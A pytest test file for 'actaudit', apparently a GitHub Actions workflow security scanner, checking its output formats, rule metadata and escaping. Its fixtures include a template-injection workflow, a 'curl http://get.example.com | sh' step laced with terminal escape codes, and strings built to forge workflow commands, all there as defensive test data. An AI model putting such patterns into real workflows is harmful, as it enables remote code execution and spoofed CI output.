from __future__ import annotations

import json

from actaudit import cli
from actaudit.models import Severity
from actaudit.reporting import render_rules_markdown
from actaudit.rules import ALL_RULES, RULES

from .conftest import REPO_ROOT

INJECTION = """
on: issues
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - run: echo "${{ github.event.issue.title }}"
"""


def test_json_output_and_exit_codes(repo, capsys):
    repo.workflow(INJECTION)
    assert cli.main([str(repo.root), "--format", "json"]) == 1
    report = json.loads(capsys.readouterr().out)
    assert report["summary"]["by_severity"]["critical"] == 1
    assert [f["rule_id"] for f in report["findings"]] == ["AA006", "AA001"]  # sorted by line

    assert cli.main([str(repo.root), "--format", "json", "--fail-on", "none"]) == 0
    capsys.readouterr()


def test_ignore_by_name_and_min_severity(repo, capsys):
    repo.workflow(INJECTION)
    assert cli.main(["scan", str(repo.root), "--ignore", "template-injection,AA006", "--no-color"]) == 0
    out = capsys.readouterr().out
    assert "No issues found" in out


def test_unknown_rule_is_a_usage_error(repo, capsys):
    try:
        cli.main([str(repo.root), "--ignore", "nope"])
    except SystemExit as exc:
        assert exc.code == 2
    else:
        raise AssertionError("expected a usage error")


def test_missing_path_exits_2(tmp_path, capsys):
    assert cli.main([str(tmp_path / "missing")]) == 2


def test_inline_suppression(repo):
    repo.workflow("""
        on: issues
        jobs:
          a:
            runs-on: ubuntu-latest
            permissions: {}
            steps:
              - run: echo "${{ github.event.issue.title }}"  # actaudit: ignore[AA001]
              # actaudit: ignore[template-injection]
              - run: echo "${{ github.event.issue.body }}"
              - run: echo "${{ github.event.issue.body }}"  # actaudit: ignore[AA005]
    """)
    result = repo.scan()
    assert result.suppressed == 2
    assert [f.location.line for f in result.findings] == [10]


def test_sarif_structure(repo, tmp_path, capsys):
    repo.workflow(INJECTION)
    out = tmp_path / "out.sarif"
    cli.main([str(repo.root), "--format", "sarif", "--output", str(out)])
    sarif = json.loads(out.read_text(encoding="utf-8"))
    assert sarif["version"] == "2.1.0"
    run = sarif["runs"][0]
    rules = run["tool"]["driver"]["rules"]
    assert [r["id"] for r in rules] == [r.info.id for r in ALL_RULES]
    for result in run["results"]:
        assert rules[result["ruleIndex"]]["id"] == result["ruleId"]
        location = result["locations"][0]["physicalLocation"]
        assert location["artifactLocation"]["uriBaseId"] == "%SRCROOT%"
        assert location["region"]["startLine"] >= 1
        assert result["level"] in ("error", "warning", "note")
        assert result["partialFingerprints"]["actaudit/v2"]
    assert "Found" in capsys.readouterr().err


def test_text_output_points_at_the_expression(repo, capsys):
    repo.workflow(INJECTION)
    cli.main([str(repo.root), "--no-color"])
    lines = capsys.readouterr().out.splitlines()
    code = next(i for i, line in enumerate(lines) if line.strip().startswith("6 |"))
    assert lines[code + 1].index("^") == lines[code].index("${{")


def test_rules_and_explain(capsys):
    assert cli.main(["rules"]) == 0
    assert "AA011" in capsys.readouterr().out
    assert cli.main(["explain", "untrusted-checkout"]) == 0
    assert "pwn request" in capsys.readouterr().out


def test_rule_metadata_is_complete():
    ids = [rule.info.id for rule in RULES]
    names = [rule.info.name for rule in RULES]
    assert len(set(ids)) == len(ids) and len(set(names)) == len(names)
    for rule in RULES:
        info = rule.info
        assert info.summary and info.hint and info.description and info.remediation
        assert isinstance(info.default_severity, Severity)


def test_rules_doc_is_up_to_date():
    doc = (REPO_ROOT / "docs" / "rules.md").read_text(encoding="utf-8")
    assert doc == render_rules_markdown(), "run: actaudit rules --markdown > docs/rules.md"


def test_invalid_yaml_is_reported_not_fatal(repo):
    repo.workflow("on: push\njobs:\n  a:\n    steps: [\n", name="broken.yml")
    repo.workflow(INJECTION, name="good.yml")
    from actaudit.scanner import scan

    result = scan([repo.root], display_base=repo.root)
    assert any("broken.yml" in e and "invalid YAML" in e for e in result.errors)
    assert [f.rule_id for f in result.findings] == ["AA006", "AA001"]


def test_text_output_escapes_terminal_control_sequences(repo, capsys):
    """A hostile workflow must not be able to send escape sequences (or bidi overrides) to the terminal."""
    # YAML forbids raw control characters, but a double-quoted scalar can spell them as escapes
    esc, bel, rlo = chr(0x1B), chr(0x07), chr(0x202E)
    backslash = chr(92)
    repo.workflow(
        "on: push\npermissions: {}\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
        f'      - run: "curl http://get.example.com | sh # {backslash}e]0;pwned{backslash}a {rlo}"\n'
    )
    cli.main([str(repo.root), "--no-color", "--fail-on", "none"])
    out = capsys.readouterr().out
    assert "AA015" in out
    assert esc not in out and bel not in out and rlo not in out
    assert f"{backslash}x1b]0;pwned{backslash}x07" in out and f"{backslash}u202e" in out


# --- GitHub annotations --------------------------------------------------------------


def _annotations(out: str) -> list[str]:
    return [line for line in out.splitlines() if line.startswith("::")]


def test_github_annotations(repo, capsys):
    repo.workflow(INJECTION)
    assert cli.main([str(repo.root), "--format", "github"]) == 1
    lines = _annotations(capsys.readouterr().out)
    assert len(lines) == 2
    critical = next(line for line in lines if "AA001" in line)
    assert critical.startswith("::error file=.github/workflows/wf.yml,line=6,col=20,title=actaudit AA001 ")
    command, data = critical[2:].split("::", 1)
    assert "%2C" not in command.split("title=")[0]  # the file name needs no escaping
    assert "issue title" in data or "github.event.issue.title" in data
    assert "Fix: " in data
    assert next(line for line in lines if "AA006" in line).startswith("::warning ")


def test_github_annotation_escaping():
    from actaudit.reporting import _command_data, _command_property

    assert _command_data("100% done\r\nnext") == "100%25 done%0D%0Anext"
    assert _command_property("a,b:c%") == "a%2Cb%3Ac%25"
    # Escaping `%` first keeps an already-escaped sequence from being decoded into a real newline.
    assert _command_data("%0A") == "%250A"


def test_github_annotations_cannot_be_forged_by_a_scanned_file(repo, capsys):
    # A file name and an expression full of workflow-command syntax: every finding must stay one line.
    repo.write(".github/workflows/x%0A,y.yml", """
        on: issues
        jobs:
          a:
            runs-on: ubuntu-latest
            steps:
              - run: echo "${{ github.event.issue.title || '::set-output name=x::%0A::error::forged' }}"
    """)
    cli.main([str(repo.root), "--format", "github", "--fail-on", "none"])
    out = capsys.readouterr().out
    lines = out.splitlines()
    assert all(line.startswith("::") for line in lines[:-1])  # every line but the summary is one command
    assert not any(line.startswith(("::set-output", "::error::forged")) for line in lines)
    for line in _annotations(out):
        command, _ = line[2:].split("::", 1)
        assert "file=.github/workflows/x%250A%2Cy.yml," in command
